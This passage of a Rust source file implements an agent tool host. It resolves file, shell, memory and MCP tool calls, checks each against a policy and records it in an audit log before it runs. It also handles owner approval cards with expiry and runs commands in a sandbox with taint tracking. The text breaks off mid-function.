//! `CoreToolHost` (plan §1 b4, §5): the core side of a turn's tool calls.
//! Each call is resolved, decided by `oly_policy`, audited **before** it runs
//! (in the same transaction as the decision: if the record fails, nothing
//! runs), asked to the owner when needed (one card per action, 15 minutes,
//! native dialog), decided again after the answer (no TOCTOU), run, audited
//! again with its result, and answered with one `ToolOutput`.
//! MCP tools join with the `mcp.*` slice.

use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU32, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime};

use futures_util::future::{BoxFuture, join_all};
use oly_agents::native::tool_step;
use oly_agents::tools::{
    self, Provenance, ToolCall, ToolHost, ToolOutput, ToolSpec, TurnFlags, fs, memory as mtools,
    shell,
};
use oly_domain::ApiError;
use oly_domain::events::{EventData, StreamBatch, StreamDelta, StreamKind, ToolStatus, ToolStep};
use oly_domain::policy::{
    Approval, ApprovalAction, ApprovalItem, ApprovalItemKind, ApprovalStatus, RiskLevel, RiskReason,
};
use oly_policy::{AgentRules, AlwaysRule, Decision, Request, TaskState};
use oly_store::repo::audit::NewAuditRow;
use oly_store::repo::memory::{self as mrepo, Author, MemoryEdit, NewMemory};
use oly_store::repo::{approvals, grants, work_taint};
use serde_json::{Value, json};
use tokio::sync::oneshot;
use tokio_util::sync::CancellationToken;

use crate::agents::{sha256_hex, tilde};
use crate::approvals::{CARD_TEXT_MAX, arguments, cut_reason, dialog, diff, plain, word};
use crate::audit::AuditLog;
use crate::grants::{exec_always_asks, visible};
use crate::{Core, iso, new_id, now_iso, store_err};

/// A11 / A-12: an approval waits this long, then the call gets `approval_expired`.
pub const APPROVAL_TTL: Duration = oly_policy::APPROVAL_TTL;
/// Read and execute for every command the agent runs (system libraries).
pub(crate) const SYSTEM_DIRS: &[&str] = &["/usr", "/bin", "/lib", "/lib64", "/etc"];

/// What the owner answered for one card.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Verdict {
    Approved,
    Denied,
}

/// One call, resolved: what the policy sees and what runs.
#[derive(Debug, Clone)]
enum Op {
    List {
        root: PathBuf,
        rel: PathBuf,
    },
    Read {
        root: PathBuf,
        rel: PathBuf,
    },
    Search {
        root: PathBuf,
        rel: PathBuf,
        query: String,
    },
    Write {
        root: PathBuf,
        rel: PathBuf,
        content: String,
    },
    Edit {
        root: PathBuf,
        rel: PathBuf,
        old: String,
        new: String,
    },
    Delete {
        root: PathBuf,
        rel: PathBuf,
    },
    Exec {
        argv: Vec<String>,
        cwd: PathBuf,
        network: bool,
        timeout: Duration,
        shell_syntax: bool,
    },
    MemSave(mtools::SaveArgs),
    MemFind(mtools::FindArgs),
    MemFix(mtools::FixArgs),
    MemDrop(mtools::DropArgs),
    /// Index into `CoreToolHost::mcp_tools`, and the arguments object.
    Mcp {
        tool: usize,
        args: Value,
    },
}

/// A call waiting for the owner: index, call, action, risk, reasons, "Sempre" scope.
type Ask<'a> = (
    usize,
    &'a Prepared,
    ApprovalAction,
    RiskLevel,
    Vec<RiskReason>,
    Option<String>,
);

struct Prepared {
    op: Op,
    /// Agent's reason for the card (untrusted, shown in quotes).
    reason: Option<String>,
    /// SHA-256 of the call (name and arguments): what an approval covers.
    hash: String,
}

impl Op {
    fn full(root: &Path, rel: &Path) -> PathBuf {
        if rel.as_os_str().is_empty() {
            root.to_owned()
        } else {
            root.join(rel)
        }
    }

    fn path(&self) -> Option<PathBuf> {
        match self {
            Op::List { root, rel }
            | Op::Read { root, rel }
            | Op::Search { root, rel, .. }
            | Op::Write { root, rel, .. }
            | Op::Edit { root, rel, .. }
            | Op::Delete { root, rel } => Some(Op::full(root, rel)),
            _ => None,
        }
    }

    /// The audit action and kind.
    fn action(&self) -> (&'static str, &'static str) {
        match self {
            Op::List { .. } => ("fs.list", "file"),
            Op::Read { .. } | Op::Search { .. } => ("fs.read", "file"),
            Op::Write { .. } => ("fs.write", "file"),
            Op::Edit { .. } => ("fs.edit", "file"),
            Op::Delete { .. } => ("fs.delete", "file"),
            Op::Exec { .. } => ("exec", "command"),
            Op::MemSave(_) => ("memory.save", "memory"),
            Op::MemFind(_) => ("memory.find", "memory"),
            Op::MemFix(_) => ("memory.fix", "memory"),
            Op::MemDrop(_) => ("memory.drop", "memory"),
            Op::Mcp { .. } => ("mcp.call", "mcp"),
        }
    }

    /// Actions with a result get a second `*.done` record (D-M2-13).
    fn has_done(&self) -> bool {
        matches!(
            self,
            Op::Write { .. }
                | Op::Edit { .. }
                | Op::Delete { .. }
                | Op::Exec { .. }
                | Op::Mcp { .. }
        )
    }

    /// The action itself, without what the agent may reword to ask again (its
    /// reason, the time limit): what an owner's "no" covers for the task.
    fn identity(&self) -> String {
        let mut op = self.clone();
        if let Op::Exec { timeout, .. } = &mut op {
            *timeout = Duration::ZERO;
        }
        sha256_hex(format!("{op:?}").as_bytes())
    }

    fn resource(&self) -> String {
        match self {
            Op::Exec { argv, .. } => {
                visible(&argv.iter().map(|a| word(a)).collect::<Vec<_>>().join(" "))
            }
            Op::MemSave(_) | Op::MemFind(_) => "memory".into(),
            Op::MemFix(a) => a.memory_id.clone(),
            Op::MemDrop(a) => a.memory_id.clone(),
            Op::Mcp { .. } => "mcp".into(),
            other => visible(&tilde(&other.path().unwrap_or_default().to_string_lossy())),
        }
    }
}

fn output(
    text: impl Into<String>,
    is_error: bool,
    provenance: Provenance,
    taints: bool,
) -> ToolOutput {
    ToolOutput {
        text: text.into(),
        is_error,
        provenance,
        taints,
        info: Default::default(),
    }
}

fn refusal(code: &str) -> ToolOutput {
    output(format!("error: {code}"), true, Provenance::Policy, false)
}

fn call_hash(call: &ToolCall) -> String {
    let value = json!({"name": call.name, "input": call.input.as_ref().ok()});
    sha256_hex(value.to_string().as_bytes())
}

fn parse<T: serde::de::DeserializeOwned>(call: &ToolCall) -> Result<T, ToolOutput> {
    let input = call
        .input
        .as_ref()
        .map_err(|_| refusal("invalid_tool_arguments"))?;
    serde_json::from_value(input.clone()).map_err(|_| refusal("invalid_tool_arguments"))
}

pub(crate) struct CoreToolHost {
    pub core: Arc<Core>,
    pub agent_id: String,
    pub task_id: String,
    pub thread_id: String,
    pub work_dir: PathBuf,
    /// Set when `work_dir` is a project session's folder, not the agent's own.
    pub session: Option<crate::workspaces::SessionFolder>,
    /// A session with no bot: no memory.
    pub direct: bool,
    pub exec: bool,
    pub budget: Mutex<mtools::WriteBudget>,
    pub denials: AtomicU32,
    /// [`Op::identity`] of what the owner refused, or let expire: not asked again (C-14).
    pub refused: Mutex<HashSet<String>>,
    /// The brake that ended the task ([`ToolHost::stopped`]).
    pub stopped: OnceLock<&'static str>,
    /// The MCP tools the user allowed for this agent, pinned (plan §6.3).
    pub mcp_tools: Vec<crate::mcp::BoundTool>,
    /// The team this turn coordinates, if any (M3, HUB-06).
    pub team: Option<crate::teams::TeamCtx>,
}

impl CoreToolHost {
    /// The agent's rules as stored now: read on every batch, so a change of
    /// the Permissions tab applies to the next call.
    pub(crate) async fn rules(&self) -> Result<AgentRules, ApiError> {
        let id = self.agent_id.clone();
        let g = self
            .core
            .store
            .read(move |c| grants::get(c, &id))
            .await
            .map_err(store_err)?
            .ok_or_else(|| ApiError::new("not_found"))?;
        let isolation = oly_sandbox::isolation_status();
        Ok(AgentRules {
            work_dir: self.work_dir.clone(),
            // In a project, only the session's folder: not what the bot has elsewhere.
            folders: match self.session {
                Some(_) => vec![],
                None => self.core.live_folders(&g.folders, &self.work_dir),
            },
            deny: self.core.deny_list(),
            exec_enabled: g.exec_enabled,
            exec_allow: g
                .exec_allow
                .iter()
                .map(|p| p.split_whitespace().map(str::to_owned).collect())
                .collect(),
            confirm: g.confirm,
            always: g
                .rules
                .iter()
                .map(|r| AlwaysRule {
                    action: r.action,
                    scope: r.scope.clone(),
                })
                .collect(),
            exec_always_asks: exec_always_asks(&isolation),
        })
    }

    /// Granted roots for `fs::resolve`: the work folder and every granted one.
    fn roots(&self, rules: &AgentRules) -> Vec<PathBuf> {
        std::iter::once(self.work_dir.clone())
            .chain(
                rules
                    .folders
                    .iter()
                    .filter(|f| f.read)
                    .map(|f| f.path.clone()),
            )
            .collect()
    }

    fn prepare(&self, call: &ToolCall, rules: &AgentRules) -> Result<Prepared, ToolOutput> {
        let roots = self.roots(rules);
        let resolve = |p: Option<&str>| {
            fs::resolve(p.unwrap_or("."), &self.work_dir, &roots).map_err(|e| refusal(e.code()))
        };
        let (op, reason) = match call.name.as_str() {
            "fs_list" => {
                let a: fs::PathArgs = parse(call)?;
                let (root, rel) = resolve(a.path.as_deref())?;
                (Op::List { root, rel }, a.reason)
            }
            "fs_read" => {
                let a: fs::PathArgs = parse(call)?;
                let (root, rel) = resolve(a.path.as_deref())?;
                (Op::Read { root, rel }, a.reason)
            }
            "fs_search" => {
                let a: fs::SearchArgs = parse(call)?;
                let (root, rel) = resolve(a.path.as_deref())?;
                (
                    Op::Search {
                        root,
                        rel,
                        query: a.query,
                    },
                    None,
                )
            }
            "fs_write" => {
                let a: fs::WriteArgs = parse(call)?;
                let (root, rel) = resolve(Some(&a.path))?;
                (
                    Op::Write {
                        root,
                        rel,
                        content: a.content,
                    },
                    a.reason,
                )
            }
            "fs_edit" => {
                let a: fs::EditArgs = parse(call)?;
                let (root, rel) = resolve(Some(&a.path))?;
                (
                    Op::Edit {
                        root,
                        rel,
                        old: a.old,
                        new: a.new,
                    },
                    a.reason,
                )
            }
            "fs_delete" => {
                let a: fs::PathArgs = parse(call)?;
                let (root, rel) = resolve(a.path.as_deref())?;
                (Op::Delete { root, rel }, a.reason)
            }
            "shell_run" if self.exec => {
                let a: shell::ShellArgs = parse(call)?;
                if a.argv.is_empty() {
                    return Err(refusal("invalid_tool_arguments"));
                }
                let cwd = match &a.cwd {
                    None => self.work_dir.clone(),
                    Some(c) => {
                        let (root, rel) = resolve(Some(c))?;
                        Op::full(&root, &rel)
                    }
                };
                let writable: Vec<PathBuf> = std::iter::once(self.work_dir.clone())
                    .chain(
                        rules
                            .folders
                            .iter()
                            .filter(|f| f.write)
                            .map(|f| f.path.clone()),
                    )
                    .collect();
                let program = shell::resolve_program(&a.argv[0], &cwd, &writable)
                    .ok_or_else(|| refusal("command_not_found"))?;
                let mut argv = a.argv.clone();
                argv[0] = program.to_string_lossy().into_owned();
                let shell_syntax = shell::shell_syntax(&a.argv);
                (
                    Op::Exec {
                        argv,
                        cwd,
                        network: a.network,
                        timeout: a.timeout(),
                        shell_syntax,
                    },
                    a.reason,
                )
            }
            n if self.direct && n.starts_with("memory_") => return Err(refusal("unknown_tool")),
            "memory_save" => (Op::MemSave(parse(call)?), None),
            "memory_find" => (Op::MemFind(parse(call)?), None),
            "memory_fix" => (Op::MemFix(parse(call)?), None),
            "memory_drop" => (Op::MemDrop(parse(call)?), None),
            name if name.starts_with("mcp__") => {
                let tool = self
                    .mcp_tools
                    .iter()
                    .position(|t| t.model_name == name)
                    .ok_or_else(|| refusal("unknown_tool"))?;
                let args = call
                    .input
                    .clone()
                    .map_err(|_| refusal("invalid_tool_arguments"))?;
                if !args.is_object() {
                    return Err(refusal("invalid_tool_arguments"));
                }
                (Op::Mcp { tool, args }, None)
            }
            _ => return Err(refusal("unknown_tool")),
        };
        Ok(Prepared {
            op,
            reason,
            hash: call_hash(call),
        })
    }

    /// `git add` and `git commit` of a session in its own worktree, with no card: they
    /// run with [`crate::git::plain_commit_env`], so nothing the agent wrote runs and
    /// the commit stays in a folder it writes freely. A project with hooks asks, since
    /// a hook may call a script of the repository. Only what this host runs itself (a
    /// CLI's shell has network and its own login) and only under full isolation.
    fn commits_in_worktree(
        &self,
        argv: &[String],
        rules: &AgentRules,
        network: bool,
        shell_syntax: bool,
    ) -> bool {
        let own = self
            .session
            .as_ref()
            .is_some_and(|s| s.worktree && !s.hooks);
        let git = argv.first().is_some_and(|p| {
            Path::new(p).file_name().is_some_and(|n| n == "git")
                && SYSTEM_DIRS.iter().any(|d| Path::new(p).starts_with(d))
        });
        own && git
            && rules.exec_enabled
            && !network
            && !shell_syntax
            && matches!(argv.get(1).map(String::as_str), Some("add" | "commit"))
            && oly_sandbox::isolation_status().level == oly_domain::policy::IsolationLevel::Full
    }

    /// The agent's own memories need no policy; everything else is decided.
    fn decide(&self, p: &Prepared, rules: &AgentRules, tainted: bool) -> Decision {
        let task = TaskState {
            tainted,
            denials: self.denials.load(Ordering::SeqCst),
        };
        let decision = |r: Request<'_>| oly_policy::decide(rules, &r, task);
        match &p.op {
            Op::List { .. } => decision(Request::List {
                path: &p.op.path().unwrap_or_default(),
            }),
            Op::Read { .. } | Op::Search { .. } => decision(Request::Read {
                path: &p.op.path().unwrap_or_default(),
            }),
            Op::Write { .. } | Op::Edit { .. } => {
                let path = p.op.path().unwrap_or_default();
                let exists = std::fs::symlink_metadata(&path).is_ok();
                decision(Request::Write {
                    path: &path,
                    exists,
                })
            }
            Op::Delete { .. } => decision(Request::Delete {
                path: &p.op.path().unwrap_or_default(),
            }),
            Op::Exec {
                argv,
                cwd,
                network,
                shell_syntax,
                ..
            } if self.commits_in_worktree(argv, rules, *network, *shell_syntax) => Decision::Allow,
            Op::Exec {
                argv,
                cwd,
                network,
                shell_syntax,
                ..
            } => decision(Request::Exec {
                argv,
                cwd,
                network: *network,
                shell_syntax: *shell_syntax,
            }),
            Op::MemSave(_) | Op::MemFind(_) | Op::MemFix(_) | Op::MemDrop(_) => Decision::Allow,
            Op::Mcp { tool, .. } => {
                let t = &self.mcp_tools[*tool];
                decision(Request::McpTool {
                    server: &t.server_name,
                    tool: &t.def.name,
                    user_read_only: t.read_only,
                })
            }
        }
    }

    fn audit_row(
        &self,
        p: &Prepared,
        decision: &str,
        reason: Option<&str>,
        detail: Option<Value>,
    ) -> NewAuditRow {
        let (action, kind) = p.op.action();
        NewAuditRow {
            actor: format!("agent:{}", self.agent_id),
            agent_id: Some(self.agent_id.clone()),
            action: action.into(),
            kind: kind.into(),
            resource: self.resource(&p.op),
            decision: decision.into(),
            reason: reason.map(str::to_owned),
            task_id: Some(self.task_id.clone()),
            thread_id: Some(self.thread_id.clone()),
            detail,
        }
    }

    async fn append(&self, log: &AuditLog, rows: Vec<NewAuditRow>) -> Result<(), ApiError> {
        let log = log.clone();
        self.core
            .store
            .write(move |tx| {
                for r in &rows {
                    log.append(tx, r)?;
                }
                Ok(())
            })
            .await
            .map_err(store_err)
    }

    /// What a call touches, as shown on cards and in the audit log.
    fn resource(&self, op: &Op) -> String {
        let text = match op {
            Op::Mcp { tool, .. } => {
                let t = &self.mcp_tools[*tool];
                format!("mcp:{}/{}", t.server_name, visible(&t.def.name))
            }
            other => other.resource(),
        };
        self.core.redactor.redact_known(&text)
    }

    /// The action in full, for the card and the native dialog (A-11).
    async fn item(&self, op: &Op) -> ApprovalItem {
        use ApprovalItemKind as K;
        let known = |s: &str| self.core.redactor.redact_known(s);
        let changed = |kind, old: &str, new: &str| {
            let (content, hidden_bytes) = diff(&known(old), &known(new));
            ApprovalItem {
                content: Some(content),
                hidden_bytes,
                ..plain(kind, self.resource(op))
            }
        };
        match op {
            Op::Write { root, rel, content } => {
                if std::fs::symlink_metadata(Op::full(root, rel)).is_err() {
                    return changed(K::Create, "", content);
                }
                let (root, rel) = (root.clone(), rel.clone());
                // Not text, or unreadable: the new content is shown whole.
                let old = tokio::task::spawn_blocking(move || fs::read(&root, &rel))
                    .await
                    .ok()
                    .and_then(Result::ok)
                    .unwrap_or_default();
                changed(K::Replace, &old, content)
            }
            Op::Edit { old, new, .. } => changed(K::Edit, old, new),
            Op::Exec { cwd, network, .. } => ApprovalItem {
                folder: Some(visible(&tilde(&cwd.to_string_lossy()))),
                network: *network,
                ..plain(K::Run, self.resource(op))
            },
            Op::Mcp { args, .. } => {
                let json = serde_json::to_string_pretty(args).unwrap_or_default();
                let (content, hidden_bytes) = arguments(&known(&json));
                ApprovalItem {
                    content: Some(content),
                    hidden_bytes,
                    ..plain(K::Mcp, self.resource(op))
                }
            }
            _ => plain(K::Delete, self.resource(op)),
        }
    }

    /// The model reads a stored key as `[REDACTED]`: writing that text back over
    /// the file would lose the key, and no diff could show it.
    fn erases_a_key(&self, op: &Op) -> bool {
        let Op::Write { root, rel, content } = op else {
            return false;
        };
        content.contains(oly_secrets::REDACTED)
            && fs::read(root, rel).is_ok_and(|old| self.core.redactor.redact_known(&old) != old)
    }

    /// Counts a refusal by the policy; the last one ends the task (A-01).
    fn denied(&self) {
        if self.denials.fetch_add(1, Ordering::SeqCst) + 1 >= oly_policy::MAX_DENIALS_PER_TASK {
            let _ = self.stopped.set("policy_abuse");
        }
    }

    /// The audit record of a file call refused while resolving its path.
    fn refused_row(&self, call: &ToolCall, out: &ToolOutput) -> Option<NewAuditRow> {
        let action = match call.name.as_str() {
            "fs_list" => "fs.list",
            "fs_read" | "fs_search" => "fs.read",
            "fs_write" => "fs.write",
            "fs_edit" => "fs.edit",
            "fs_delete" => "fs.delete",
            _ => return None,
        };
        let path = call.input.as_ref().ok()?.get("path")?.as_str()?;
        Some(NewAuditRow {
            actor: format!("agent:{}", self.agent_id),
            agent_id: Some(self.agent_id.clone()),
            action: action.into(),
            kind: "file".into(),
            resource: visible(path),
            decision: "deny".into(),
            reason: out.text.strip_prefix("error: ").map(str::to_owned),
            task_id: Some(self.task_id.clone()),
            thread_id: Some(self.thread_id.clone()),
            detail: None,
        })
    }

    fn step(&self, call: &ToolCall, status: ToolStatus, approval_id: Option<String>) {
        let step = ToolStep {
            approval_id,
            ..tool_step(&self.core.redactor, call, status, None)
        };
        self.core.hub.publish(
            &format!("task.stream:{}", self.task_id),
            now_iso(),
            EventData::TaskStream(StreamBatch {
                task_id: self.task_id.clone(),
                deltas: vec![StreamDelta {
                    kind: StreamKind::Tool,
                    text: String::new(),
                    tool: Some(step),
                }],
            }),
        );
    }

    /// One card per action for the asks of this round; waits for each answer,
    /// the expiry or the cancel. Returns the verdict per prepared index.
    async fn ask(
        &self,
        log: &AuditLog,
        calls: &[ToolCall],
        asks: Vec<Ask<'_>>,
        cancel: &CancellationToken,
    ) -> Vec<(usize, Option<String>, Result<Verdict, &'static str>)> {
        let refuse = |why| asks.iter().map(|a| (a.0, None, Err(why))).collect();
        // One round waits for all its answers, so these are the task's pending
        // requests. More than the owner can read at once: none is shown, and
        // the model may ask again for fewer (A-12).
        if asks.len() > oly_policy::MAX_PENDING_PER_TASK as usize {
            return refuse("too_many_requests");
        }
        let mut cards: Vec<(ApprovalAction, Vec<usize>)> = Vec::new();
        for (i, _, action, ..) in &asks {
            match cards.iter_mut().find(|(a, _)| a == action) {
                Some((_, v)) => v.push(*i),
                None => cards.push((*action, vec![*i])),
            }
        }
        // Brake (A-12): a task that keeps asking ends; the owner's next message
        // goes on from here.
        let (task, since) = (
            self.task_id.clone(),
            iso(SystemTime::now() - oly_policy::APPROVAL_BURST_WINDOW),
        );
        let recent = self
            .core
            .store
            .read(move |c| approvals::count_since(c, &task, &since))
            .await
            .unwrap_or(u32::MAX);
        if recent.saturating_add(cards.len() as u32) > oly_policy::MAX_APPROVALS_PER_BURST {
            let _ = self.stopped.set("approval_limit");
            return refuse("approval_limit");
        }
        self.task_status(oly_domain::events::TaskStatus::WaitingApproval);
        let futures = cards.into_iter().map(|(action, idx)| {
            let members: Vec<_> = asks.iter().filter(|a| idx.contains(&a.0)).collect();
            async move {
                let rank = |r: RiskLevel| match r {
                    RiskLevel::Low => 0,
                    RiskLevel::Medium => 1,
                    RiskLevel::High => 2,
                };
                let risk = members
                    .iter()
                    .map(|m| m.3)
                    .max_by_key(|r| rank(*r))
                    .unwrap_or(RiskLevel::Medium);
                let mut reasons: Vec<RiskReason> = Vec::new();
                for m in &members {
                    for r in &m.4 {
                        if !reasons.contains(r) {
                            reasons.push(*r);
                        }
                    }
                }
                let always_scope = if members.len() == 1 {
                    members[0].5.clone()
                } else {
                    None
                };
                let id = new_id("apr");
                let expires_at = iso(SystemTime::now() + APPROVAL_TTL);
                let items = join_all(members.iter().map(|m| self.item(&m.1.op))).await;
                let resources: Vec<String> = items.iter().map(|i| i.resource.clone()).collect();
                let folder = match &members[0].1.op {
                    Op::Exec { .. } => items[0].folder.clone(),
                    op => op
                        .path()
                        .and_then(|p| p.parent().map(|f| visible(&tilde(&f.to_string_lossy())))),
                };
                let agent_reason = members
                    .iter()
                    .find_map(|m| m.1.reason.clone())
                    .map(|r| cut_reason(&visible(&self.core.redactor.redact_known(&r))));
                // Shown whole or not at all: a long one hides its end off the screen.
                if resources.iter().map(|r| r.chars().count()).sum::<usize>() > CARD_TEXT_MAX {
                    return idx
                        .into_iter()
                        .map(|i| (i, None, Err("request_too_long")))
                        .collect::<Vec<_>>();
                }
                let approval = Approval {
                    id: id.clone(),
                    task_id: self.task_id.clone(),
                    agent_id: self.agent_id.clone(),
                    thread_id: Some(self.thread_id.clone()),
                    action,
                    resources: resources.clone(),
                    items,
                    folder,
                    agent_reason,
                    risk,
                    risk_reasons: reasons,
                    always_scope,
                    status: ApprovalStatus::Pending,
                    requested_at: now_iso(),
                    expires_at: expires_at.clone(),
                    decided_at: None,
                };
                let (tx, rx) = oneshot::channel();
                self.core
                    .waiters
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .insert(id.clone(), tx);
                let new = approvals::NewApproval {
                    id: id.clone(),
                    task_id: self.task_id.clone(),
                    agent_id: self.agent_id.clone(),
                    thread_id: Some(self.thread_id.clone()),
                    action,
                    action_hashes: members.iter().map(|m| m.1.hash.clone()).collect(),
                    detail: serde_json::to_value(&approval).unwrap_or(Value::Null),
                    expires_at,
                };
                let request = NewAuditRow {
                    actor: format!("agent:{}", self.agent_id),
                    agent_id: Some(self.agent_id.clone()),
                    action: "approval.request".into(),
                    kind: "approval".into(),
                    resource: resources.join(", "),
                    decision: "allow".into(),
                    task_id: Some(self.task_id.clone()),
                    thread_id: Some(self.thread_id.clone()),
                    detail: Some(json!({"approval_id": id, "risk": risk})),
                    ..NewAuditRow::default()
                };
                let log = log.clone();
                let saved = self
                    .core
                    .store
                    .write(move |t| {
                        approvals::insert(t, &new)?;
                        log.append(t, &request)
                    })
                    .await;
                if saved.is_err() {
                    self.core
                        .waiters
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .remove(&id);
                    return idx
                        .into_iter()
                        .map(|i| (i, None, Err("internal")))
                        .collect::<Vec<_>>();
                }
                for i in &idx {
                    self.step(&calls[*i], ToolStatus::WaitingApproval, Some(id.clone()));
                }
                self.core.hub.publish(
                    "approval.requested",
                    now_iso(),
                    EventData::ApprovalRequested(approval),
                );
                let verdict = tokio::select! {
                    biased;
                    _ = cancel.cancelled() => Err("cancelled"),
                    r = rx => r.map_err(|_| "cancelled"),
                    _ = tokio::time::sleep(APPROVAL_TTL) => Err("approval_expired"),
                };
                self.core
                    .waiters
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .remove(&id);
                if let Err(why) = verdict {
                    let task = self.task_id.clone();
                    let _ = self
                        .core
                        .store
                        .write(move |t| {
                            if why == "approval_expired" {
                                // A second of slack: the timer and `expires_at` may round apart.
                                approvals::expire_due(
                                    t,
                                    &iso(SystemTime::now() + Duration::from_secs(1)),
                                )?;
                            } else {
                                approvals::cancel_for_task(t, &task)?;
                            }
                            Ok(())
                        })
                        .await;
                    self.core.publish_decided(&id).await;
                }
                idx.into_iter()
                    .map(|i| (i, Some(id.clone()), verdict))
                    .collect::<Vec<_>>()
            }
        });
        let verdicts = join_all(futures).await.into_iter().flatten().collect();
        self.task_status(oly_domain::events::TaskStatus::Running);
        verdicts
    }

    /// `task.updated` while the turn waits for the owner (and back).
    fn task_status(&self, status: oly_domain::events::TaskStatus) {
        self.core.hub.publish(
            "task.updated",
            now_iso(),
            EventData::TaskUpdated(oly_domain::events::TaskUpdate {
                task_id: self.task_id.clone(),
                thread_id: self.thread_id.clone(),
                status,
                message_id: None,
                error: None,
            }),
        );
    }

    /// Marks what this turn writes at `rel` as possible outside content.
    async fn taint(&self, rel: String) -> Result<(), ApiError> {
        let Some(s) = &self.session else {
            return self.core.taint_work(&self.agent_id, rel).await;
        };
        let id = s.workspace_id.clone();
        self.core
            .store
            .write(move |tx| work_taint::mark_workspace(tx, &id, &rel))
            .await
            .map_err(store_err)
    }

    /// `path` relative to the work folder, as the marks name it.
    fn in_work(&self, path: &Path) -> Option<String> {
        let rel = path.strip_prefix(&self.work_dir).ok()?;
        let rel = rel.to_string_lossy().into_owned();
        // The same file under another case.
        Some(if cfg!(windows) {
            rel.to_lowercase()
        } else {
            rel
        })
    }

    /// Whether what is at `path` may be outside content (D-8): it is out of the
    /// work folder, or was written there after some conversation read any.
    async fn untrusted(&self, path: &Path) -> bool {
        // A repository is outside content, unless the owner trusts the project.
        if self.session.as_ref().is_some_and(|s| !s.trusted) {
            return true;
        }
        let Some(rel) = self.in_work(path) else {
            return true;
        };
        let agent = self.agent_id.clone();
        let workspace = self.session.as_ref().map(|s| s.workspace_id.clone());
        self.core
            .store
            .read(move |c| match workspace {
                Some(w) => work_taint::covers_workspace(c, &w, &rel),
                None => work_taint::covers(c, &agent, &rel),
            })
            .await
            .unwrap_or(true)
    }

    /// Runs one allowed call; `(output, detail for *.done)`.
    async fn run(
        &self,
        p: &Prepared,
        tainted: bool,
        cancel: &CancellationToken,
    ) -> (ToolOutput, Option<Value>) {
        let file = |path: &Path| Provenance::File(path.to_string_lossy().into_owned());
        let blocking = |f: Box<dyn FnOnce() -> Result<String, fs::FsError> + Send>| async move {
            tokio::task::spawn_blocking(f)
                .await
                .unwrap_or(Err(fs::FsError::NotFound))
        };
        // The mark goes before the write, and a read looks for it after reading:
        // no conversation reads the content without the mark.
        if tainted
            && let Op::Write { .. } | Op::Edit { .. } = &p.op
            && let Some(rel) = self.in_work(&p.op.path().unwrap_or_default())
            && let Err(e) = self.taint(rel).await
        {
            return (refusal(&e.code), None);
        }
        match p.op.clone() {
            Op::List { root, rel } => {
                let path = Op::full(&root, &rel);
                let r = blocking(Box::new(move || fs::list(&root, &rel))).await;
                (fs_out(r, file(&path), self.untrusted(&path).await), None)
            }
            Op::Read { root, rel } => {
                let path = Op::full(&root, &rel);
                let r = blocking(Box::new(move || fs::read(&root, &rel))).await;
                (fs_out(r, file(&path), self.untrusted(&path).await), None)
            }
            Op::Search { root, rel, query } => {
                let path = Op::full(&root, &rel);
                let r = blocking(Box::new(move || fs::search(&root, &rel, &query))).await;
                (fs_out(r, file(&path), self.untrusted(&path).await), None)
            }
            Op::Write { root, rel, content } => {
                let path = Op::full(&root, &rel);
                let (bytes, sha) = (content.len(), sha256_hex(content.as_bytes()));
                let r = blocking(Box::new(move || fs::write(&root, &rel, &content))).await;
                let ok = r.is_ok();
                (
                    fs_out(r, file(&path), false),
                    Some(json!({"bytes": bytes, "sha256": sha, "ok": ok})),
                )
            }
            Op::Edit {
                root,
                rel,
                old,
                new,
            } => {
                let path = Op::full(&root, &rel);
                let r = blocking(Box::new(move || fs::edit(&root, &rel, &old, &new))).await;
                let ok = r.is_ok();
                (fs_out(r, file(&path), false), Some(json!({"ok": ok})))
            }
            Op::Delete { root, rel } => {
                let path = Op::full(&root, &rel);
                let r = blocking(Box::new(move || fs::delete(&root, &rel))).await;
                let ok = r.is_ok();
                (fs_out(r, file(&path), false), Some(json!({"ok": ok})))
            }
            Op::Exec {
                argv,
                cwd,
                network,
                timeout,
                ..
            } => {
                let rules = match self.rules().await {
                    Ok(r) => r,
                    Err(e) => return (refusal(&e.code), None),
                };
                let program = PathBuf::from(&argv[0]);
                // Same line as D-8: only what the agent's own folder can hold is
                // clean, but for what is marked there. Other folders and the
                // network bring outside content.
                let taints = network
                    || rules
                        .folders
                        .iter()
                        .any(|f| f.read && f.path != self.work_dir)
                    || self.untrusted(&self.work_dir).await;
                // It may write anywhere in the folder, what it read included.
                if (tainted || taints)
                    && let Err(e) = self.taint(String::new()).await
                {
                    return (refusal(&e.code), None);
                }
                let mut policy = oly_sandbox::SpawnPolicy {
                    read_exec: SYSTEM_DIRS.iter().map(PathBuf::from).collect(),
                    read_write: std::iter::once(self.work_dir.clone())
                        .chain(
                            rules
                                .folders
                                .iter()
                                .filter(|f| f.write)
                                .map(|f| f.path.clone()),
                        )
                        // Git does not start without it, nor do many others.
                        .chain(["/dev/null".into()])
                        .collect(),
                    read_only: rules
                        .folders
                        .iter()
                        .filter(|f| f.read && !f.write)
                        .map(|f| f.path.clone())
                        .chain(self.session.iter().flat_map(|s| s.read.clone()))
                        .collect(),
                    network,
                    tcp: oly_sandbox::ExtraTcp::None,
                    envs: match &self.session {
                        Some(s) if self.commits_in_worktree(&argv, &rules, network, false) => {
                            let who = s.envs.iter().filter(|(k, _)| {
                                k.starts_with("GIT_AUTHOR_") || k.starts_with("GIT_COMMITTER_")
                            });
                            let mut envs = crate::git::plain_commit_env(&self.work_dir);
                            envs.extend(who.cloned());
                            envs
                        }
                        Some(s) => s.envs.clone(),
                        None => vec![],
                    },
                    limits: oly_sandbox::Limits::AGENT,
                };
                shell::allow_program(&mut policy, &program);
                let start = Instant::now();
                match shell::run(
                    &program,
                    &argv[1..],
                    &cwd,
                    &policy,
                    oly_sandbox::Level::Unavailable,
                    timeout,
                    cancel,
                )
                .await
                {
                    Ok(r) => {
                        let detail = json!({
                            "exit": match r.ended { shell::Ended::Exited(c) => Some(c), _ => None },
                            "ended": format!("{:?}", r.ended),
                            "ms": start.elapsed().as_millis() as u64,
                        });
                        let prov = Provenance::Shell(
                            program
                                .file_name()
                                .unwrap_or_default()
                                .to_string_lossy()
                                .into_owned(),
                        );
                        (
                            output(r.to_model(), r.is_error(), prov, taints),
                            Some(detail),
                        )
                    }
                    Err(e) => (
                        refusal(match e {
